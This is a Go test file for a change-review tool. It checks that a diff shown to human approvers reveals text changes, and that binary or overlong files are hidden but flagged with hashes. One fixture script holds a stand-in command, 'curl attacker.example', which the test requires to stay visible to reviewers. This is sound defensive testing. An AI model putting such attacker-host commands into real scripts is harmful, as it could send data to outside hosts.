package promotion

import (
	"crypto/rand"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"

	"tada/internal/changelimits"
	"tada/internal/gitclone"
)

// TestDescribe: whatever passes the limits of the gate, a person can approve.
// What the page does not show is named, and can be downloaded.
func TestDescribe(t *testing.T) {
	noise := make([]byte, 3000)
	_, err := rand.Read(noise)
	require.NoError(t, err)
	long := strings.Repeat("generated line\n", maxDiff/10)
	before := map[string]string{"old.png": string(noise), "huge.txt": strings.Repeat("x\n", changelimits.MaxFile/2+1), "a.go": "one\n"}
	after := map[string]string{
		"a.go": "two\n", "logo.png": "\x89PNG\r\n\x1a\n" + string(noise), "zz.lock": long, "last.txt": "short\n",
		"script.sh": "#!/bin/sh\n# \x00\ncurl attacker.example\n", "note.txt": "hidden \x00 here, in a text that people can read\n",
		"tool": "\x7fELF\x00\x00\x00\x00\x01\x02", "limit.bin": strings.Repeat("\x00", changelimits.MaxFile),
	}
	e := describe(t, before, after)

	files := map[string]File{}
	sizes := map[string]int64{}
	for _, f := range e.Files {
		files[f.Path], sizes[f.Path] = f, f.Size
	}
	require.Empty(t, changelimits.Problems(sizes), "the gate lets it through")
	for _, line := range []string{"-one\n+two", "+short", "+curl attacker.example", "+hidden \x00 here"} {
		require.Contains(t, e.Diff, line)
	}
	require.NotContains(t, e.Diff, "generated line")
	require.LessOrEqual(t, len(e.Diff), maxDiff)

	for path, why := range map[string]NotShown{"logo.png": NotText, "tool": NotText, "limit.bin": NotText, "zz.lock": TooLong} {
		require.Equal(t, why, files[path].NotShown, path)
		require.True(t, files[path].Unseen(), path)
		require.Len(t, files[path].SHA256, 64, path)
	}
	require.Equal(t, 4, e.Unseen())
	for _, path := range []string{"a.go", "script.sh", "note.txt", "last.txt"} {
		require.Empty(t, files[path].NotShown, path)
	}
	require.Equal(t, after["logo.png"], string(files["logo.png"].download))
	require.True(t, files["zz.lock"].Difference)
	require.Contains(t, string(files["zz.lock"].download), "+generated line")
	require.Equal(t, "image/png", files["logo.png"].Type)
	require.Equal(t, "program for Linux", files["tool"].Type)
	// The name of a deleted file says everything.
	for _, path := range []string{"old.png", "huge.txt"} {
		require.Equal(t, "deleted", files[path].Kind)
		require.NotEmpty(t, files[path].NotShown, path)
		require.False(t, files[path].Unseen(), path)
	}
}

func describe(t *testing.T, before, after map[string]string) Evidence {
	t.Helper()
	dir := t.TempDir()
	git := func(args ...string) string {
		cmd := exec.CommandContext(t.Context(), "git", append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com"}, args...)...)
		cmd.Env = append(os.Environ(), "GIT_CONFIG_GLOBAL=/dev/null", "GIT_CONFIG_NOSYSTEM=1")
		out, err := cmd.CombinedOutput()
		require.NoError(t, err, string(out))
		return strings.TrimSpace(string(out))
	}
	git("init", "--quiet", "--initial-branch=main")
	for _, files := range []map[string]string{before, after} {
		git("rm", "--quiet", "-r", "--force", "--ignore-unmatch", ".")
		for name, content := range files {
			require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600))
		}
		git("add", "--all")
		git("commit", "--quiet", "--message=x")
	}
	remote := gitclone.Remote{URL: "file://" + dir, Branch: "main"}
	c, err := gitclone.Open(t.Context(), t.TempDir(), remote)
	require.NoError(t, err)
	commit, err := c.Fetch(t.Context(), remote, "refs/test/head")
	require.NoError(t, err)
	e, err := Describe(t.Context(), c, commit+"^", commit, "")
	require.NoError(t, err)
	return e
}
